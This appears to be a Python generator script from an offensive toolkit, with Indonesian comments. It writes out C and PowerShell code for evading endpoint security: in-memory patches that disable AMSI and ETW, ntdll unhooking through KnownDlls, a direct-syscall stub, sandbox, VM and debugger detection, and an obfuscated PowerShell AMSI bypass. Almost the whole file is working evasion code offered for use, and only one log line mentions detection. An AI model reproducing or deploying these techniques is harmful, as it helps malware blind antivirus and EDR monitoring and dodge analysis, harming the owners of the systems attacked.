#!/usr/bin/env python3
"""offensive-edr-evasion - generator for the evasion stack.

Emits buildable snippets: AMSI patch, ETW patch, ntdll unhooking, direct syscall
stub, and sandbox/VM checks. `--out DIR` writes one file per technique; nothing
is executed here.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

C_AMSI = r'''/* AMSI patch: AmsiScanBuffer -> E_INVALIDARG (0x80070057) */
#include <windows.h>
typedef HRESULT (WINAPI *pAmsiScanBuffer)(HANDLE, PVOID, ULONG, LPCWSTR, PVOID, BOOLEAN*);
int main(void) {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return 1;
    pAmsiScanBuffer fn = (pAmsiScanBuffer)GetProcAddress(amsi, "AmsiScanBuffer");
    if (!fn) return 1;
    DWORD old;
    VirtualProtect(fn, 8, PAGE_EXECUTE_READWRITE, &old);
    unsigned char patch[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};  /* mov eax,0x80070057; ret */
    memcpy(fn, patch, sizeof(patch));
    VirtualProtect(fn, 8, old, &old);
    return 0;
}
'''

C_ETW = r'''/* ETW blind: EtwEventWrite -> ret */
#include <windows.h>
int main(void) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    void *fn = (void *)GetProcAddress(ntdll, "EtwEventWrite");
    DWORD old;
    VirtualProtect(fn, 8, PAGE_EXECUTE_READWRITE, &old);
    unsigned char patch[] = {0xC3};       /* ret */
    memcpy(fn, patch, 1);
    VirtualProtect(fn, 8, old, &old);
    return 0;
}
'''

C_UNHOOK = r'''/* ntdll unhook: copy .text from KnownDlls mapping over the hooked image */
#include <windows.h>
int main(void) {
    HANDLE sect;
    UNICODE_STRING name;
    WCHAR raw[] = L"\\KnownDlls\\ntdll.dll";
    name.Buffer = raw; name.Length = (USHORT)(wcslen(raw) * 2); name.MaximumLength = name.Length + 2;
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE, NULL, NULL);
    if (NtOpenSection(&sect, SECTION_MAP_READ, &oa) < 0) return 1;
    SECTION_MAPPED_INFORMATION *smi; SIZE_T size;
    NtMapViewOfSection(sect, GetCurrentProcess(), (PVOID *)&smi, 0, 0, NULL, &size,
                       0, MEM_TOP_DOWN, PAGE_READONLY);
    HMODULE local = GetModuleHandleA("ntdll.dll");
    HMODULE clean = (HMODULE)smi;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)clean;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE *)clean + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            DWORD old;
            VirtualProtect((BYTE *)local + sec[i].VirtualAddress, sec[i].Misc.VirtualSize,
                           PAGE_EXECUTE_READWRITE, &old);
            memcpy((BYTE *)local + sec[i].VirtualAddress,
                   (BYTE *)clean + sec[i].VirtualAddress, sec[i].Misc.VirtualSize);
            VirtualProtect((BYTE *)local + sec[i].VirtualAddress, sec[i].Misc.VirtualSize,
                           old, &old);
            break;
        }
    }
    return 0;
}
'''

C_SYSCALL = r'''/* Direct syscall stub: ambil SSN dari ntdll lalu syscall sendiri */
/* compile dengan nasm atau inline asm (MSVC x64 tidak menerima __asm) */
/* syscall.asm:
   extern NtSyscall
   NtSyscall:
       mov r10, rcx
       mov eax, edx        ; SSN
       syscall
       ret
*/
#include <windows.h>
extern NTSTATUS NtSyscall(ULONG ssn, PVOID arg1, PVOID arg2, PVOID arg3, PVOID arg4);
static DWORD ssn_of(const char *name) {
    BYTE *p = (BYTE *)GetProcAddress(GetModuleHandleA("ntdll.dll"), name);
    return *(DWORD *)(p + 4);        /* mov eax, imm32 */
}
int main(void) {
    /* contoh: NtAllocateVirtualMemory dipanggil tanpa stub ntdll */
    DWORD ssn = ssn_of("NtAllocateVirtualMemory");
    (void)ssn;
    return 0;
}
'''

C_CHECKS = r'''/* sandbox / VM / debugger checks */
#include <windows.h>
int hostile(void) {
    if (IsDebuggerPresent()) return 1;
    HANDLE t = GetCurrentProcess(); DWORD copied; DWORD_PTR mask = 0;
    if (CheckRemoteDebuggerPresent(t, &copied) && copied) return 1;
    LARGE_INTEGER a, b; QueryPerformanceCounter(&a);
    Sleep(200); QueryPerformanceCounter(&b);
    if (b.QuadPart - a.QuadPart < 100000) return 1;              /* waktu dipercepat */
    if (GetModuleHandleA("VBoxService.exe") || GetModuleHandleA("vmtoolsd.exe")) return 1;
    unsigned int cpu[4]; __cpuid(cpu, 1);
    if (cpu[2] & (1u << 31)) return 1;                           /* hypervisor bit */
    POINT p; GetCursorPos(&p);
    if (p.x == 0 && p.y == 0) return 1;                          /* tanpa mouse */
    return 0;
}
'''

PS_AMSI = r'''# AMSI bypass (PowerShell, runtime reflection)
$f = [Ref].Assembly.GetType('System.Management.Automation.Am' + 'siUtils').GetField('am' + 'siInitFailed','NonPublic,Static')
$f.SetValue($null,$true)
# verifikasi
[Ref].Assembly.GetType('System.Management.Automation.Am' + 'siUtils').GetField('am' + 'siInitFailed','NonPublic,Static').GetValue($null)
'''

TECHNIQUES = {
    "amsi-c": C_AMSI, "etw-c": C_ETW, "unhook-c": C_UNHOOK, "syscall-c": C_SYSCALL,
    "sandbox-checks-c": C_CHECKS, "amsi-ps1": PS_AMSI,
}


def run(a):
    log.banner("edr evasion")
    if a.list or not a.out:
        for name, src in TECHNIQUES.items():
            log.info(f"{name:<18} {len(src.splitlines())} baris")
        if not a.out:
            log.info("tulis dengan --out DIR, atau --show NAMA untuk isi lengkap")
        if a.show and a.show in TECHNIQUES:
            print()
            print(TECHNIQUES[a.show])
        return 0

    os.makedirs(a.out, exist_ok=True)
    for name, src in TECHNIQUES.items():
        if a.only and name not in a.only:
            continue
        path = os.path.join(a.out, name + (".ps1" if name.endswith("ps1") else ".c"))
        open(path, "w").write(src)
        log.ok(f"{path}  {len(src.splitlines())} baris")

    log.info("catatan deteksi: page RW->RX, thread tanpa image, patch byte pada "
             "ntdll/amsi.dll, dan ETW silence semuanya bisa di-log EDR modern")
    return 0


def add_args(p):
    p.add_argument("--out", default="")
    p.add_argument("--only", nargs="*", default=None)
    p.add_argument("--show", default="")
    p.add_argument("--list", action="store_true")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_edr_evasion", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
